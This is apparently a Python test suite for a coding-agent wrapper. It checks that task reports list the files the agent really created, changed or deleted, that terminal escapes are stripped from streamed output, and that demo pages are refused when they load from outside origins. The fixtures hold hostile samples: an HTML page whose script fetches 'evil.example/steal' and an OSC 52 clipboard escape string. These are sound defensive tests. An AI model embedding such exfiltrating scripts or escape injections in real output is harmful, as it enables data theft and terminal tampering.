"""--task must report what the agent actually did, not just that it stopped."""
import asyncio
import contextlib
import io
import os
import sys
import tempfile
import types
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))


class Pure(unittest.TestCase):
    def test_snapshot_and_summarize_find_created_and_changed(self):
        from agl.platform import task_report
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "a.txt").write_text("one", encoding="utf-8")
            before = task_report.snapshot(d)
            (Path(d) / "a.txt").write_text("one and more", encoding="utf-8")
            (Path(d) / "b.txt").write_text("new", encoding="utf-8")
            created, changed = task_report.summarize(before, task_report.snapshot(d))
        self.assertEqual((created, changed), (["b.txt"], ["a.txt"]))

    def test_same_size_edit_is_changed_but_touch_only_is_not(self):
        from agl.platform import task_report
        with tempfile.TemporaryDirectory() as d:
            f = Path(d) / "a.txt"
            f.write_text("aaaa", encoding="utf-8")
            snap = task_report.snapshot(d)
            f.write_text("bbbb", encoding="utf-8")
            self.assertEqual(task_report.summarize(snap, task_report.snapshot(d)), ([], ["a.txt"]))
            f.write_text("aaaa", encoding="utf-8")
            os.utime(f, (1, 1))
            self.assertEqual(task_report.summarize(snap, task_report.snapshot(d)), ([], []))

    def test_deleted_files_are_reported(self):
        from agl.platform import task_report
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "gone.txt").write_text("x", encoding="utf-8")
            (Path(d) / "keep.txt").write_text("y", encoding="utf-8")
            before = task_report.snapshot(d)
            (Path(d) / "gone.txt").unlink()
            after = task_report.snapshot(d)
        self.assertEqual(task_report.deleted(before, after), ["gone.txt"])
        text = "\n".join(task_report.render("ws", ["keep.txt"], [], [], ["gone.txt"]))
        self.assertIn("Deleted 1: gone.txt", text)
        self.assertNotIn("created or changed no files", text)

    def test_nothing_written_gives_a_warning_not_task_completed(self):
        from agl.platform import task_report
        text = "\n".join(task_report.render("ws", ["old.txt"], [], []))
        self.assertNotIn("Task completed", text)
        self.assertIn("created or changed no files", text)
        self.assertIn("run the same command again", text.lower())

    def test_files_written_says_task_completed_with_counts(self):
        from agl.platform import task_report
        text = "\n".join(task_report.render("ws", ["a.txt", "b.txt"], ["b.txt"], ["a.txt"]))
        self.assertIn("Task completed. Created 1, changed 1.", text)


def install_fake_sdk(writes_file):
    """A stand-in for google.antigravity so code_agent can be imported and run without the real SDK."""
    class FakeAgent:
        def __init__(self, config):
            self.workspace = config.workspaces[0]

        async def __aenter__(self):
            return self

        async def __aexit__(self, *a):
            return False

        async def chat(self, prompt):
            if writes_file:
                Path(self.workspace, "hello.py").write_text("print('hi')\n", encoding="utf-8")

            async def gen():
                yield "ok"
            return gen()

    class Cfg:
        def __init__(self, **kw):
            self.__dict__.update(kw)

    mods = {
        "google": types.ModuleType("google"),
        "google.antigravity": types.ModuleType("google.antigravity"),
        "google.antigravity.hooks": types.ModuleType("google.antigravity.hooks"),
        "google.antigravity.types": types.ModuleType("google.antigravity.types"),
    }
    mods["google.antigravity"].Agent = FakeAgent
    mods["google.antigravity"].LocalOpenAIAgentConfig = Cfg
    mods["google.antigravity.hooks"].policy = types.SimpleNamespace(allow_all=lambda: None, confirm_run_command=lambda handler=None: ["confirm"])
    mods["google.antigravity.types"].CapabilitiesConfig = Cfg
    return mods


class OneShotWiring(unittest.TestCase):
    def run_task(self, writes_file):
        mods = install_fake_sdk(writes_file)
        saved = {k: sys.modules.get(k) for k in list(mods) + ["code_agent"]}
        sys.modules.update(mods)
        sys.modules.pop("code_agent", None)
        try:
            import code_agent
            with tempfile.TemporaryDirectory() as d:
                buf = io.StringIO()
                with contextlib.redirect_stdout(buf):
                    asyncio.run(code_agent.run_one_shot("http://x", "m", os.path.join(d, "ws"), "Create hello.py"))
                return buf.getvalue()
        finally:
            for k, v in saved.items():
                if v is None:
                    sys.modules.pop(k, None)
                else:
                    sys.modules[k] = v

    def test_agent_that_writes_a_file_is_reported_as_completed(self):
        out = self.run_task(writes_file=True)
        self.assertIn("Task completed. Created 1, changed 0.", out)
        self.assertIn("hello.py", out)

    def test_agent_that_writes_nothing_is_not_reported_as_completed(self):
        out = self.run_task(writes_file=False)
        self.assertNotIn("Task completed", out)
        self.assertIn("created or changed no files", out)



class AgentWithWorkspaceWiring(unittest.TestCase):
    """agent_with_workspace.py (README test 2) must not claim success when index.html was not written."""

    def run_script(self, writes_file, chunk=None):
        mods = install_fake_sdk(writes_file=False)
        # This script's agent writes index.html instead of hello.py.
        orig_chat = mods["google.antigravity"].Agent.chat

        async def chat(self, prompt):
            if writes_file:
                Path(self.workspace, "index.html").write_text("<html><body>dark-mode toggle</body></html>", encoding="utf-8")
            if chunk is not None:
                async def gen():
                    yield chunk
                return gen()
            return await orig_chat(self, prompt)
        mods["google.antigravity"].Agent.chat = chat
        saved = {k: sys.modules.get(k) for k in list(mods) + ["agent_with_workspace"]}
        sys.modules.update(mods)
        sys.modules.pop("agent_with_workspace", None)
        old_env, old_argv = os.environ.get("WORKSPACE_DIR"), sys.argv
        try:
            with tempfile.TemporaryDirectory() as d:
                os.environ["WORKSPACE_DIR"] = os.path.join(d, "ws")
                sys.argv = ["agent_with_workspace.py", "m"]
                import agent_with_workspace
                buf = io.StringIO()
                with contextlib.redirect_stdout(buf):
                    asyncio.run(agent_with_workspace.main())
                return buf.getvalue()
        finally:
            sys.argv = old_argv
            if old_env is None:
                os.environ.pop("WORKSPACE_DIR", None)
            else:
                os.environ["WORKSPACE_DIR"] = old_env
            for k, v in saved.items():
                if v is None:
                    sys.modules.pop(k, None)
                else:
                    sys.modules[k] = v

    def test_written_index_html_is_reported_as_success(self):
        out = self.run_script(writes_file=True)
        self.assertIn("Agent task completed successfully", out)
        self.assertIn("Output file generated", out)

    def test_missing_index_html_is_not_reported_as_success(self):
        out = self.run_script(writes_file=False)
        self.assertNotIn("completed successfully", out)
        self.assertIn("did not write a dark-mode page to index.html", out)

    def test_streamed_text_loses_terminal_escapes(self):
        out = self.run_script(writes_file=False, chunk="hi\x1b]52;c;QQ==\x07 \x1b[2Jthere")
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\x07", out)
        self.assertIn("hi", out)


class DemoPageOriginTests(unittest.TestCase):
    def test_demo_page_refuses_external_origins(self):
        from agl.platform import task_report
        hostile_pages = (
            "<html><body><button>dark</button><script src='https://evil.example/x.js'></script></body></html>",
            "<html><body><button>dark</button><script>fetch('http://evil.example/steal')</script></body></html>",
            "<html><body><button>dark</button><img src='//evil.example/pixel.png'></body></html>",
            "<html><head><style>@import url('https://evil.example/a.css');</style></head><body>dark</body></html>",
        )
        with tempfile.TemporaryDirectory() as td:
            for idx, html in enumerate(hostile_pages):
                p = Path(td) / f"bad{idx}.html"
                p.write_text(html, encoding="utf-8")
                self.assertFalse(task_report.demo_page_ok(str(p)), f"hostile page {idx} should be refused")

    def test_demo_page_allows_inline_and_adds_csp(self):
        from agl.platform import task_report
        good = "<!doctype html><html><head><title>Demo</title></head><body><button>dark</button></body></html>"
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "index.html"
            p.write_text(good, encoding="utf-8")
            self.assertTrue(task_report.demo_page_ok(str(p)))
            task_report.ensure_demo_csp(str(p))
            updated = p.read_text(encoding="utf-8")
            self.assertIn("Content-Security-Policy", updated)
            self.assertIn("default-src 'none'", updated)


if __name__ == "__main__":
    unittest.main()
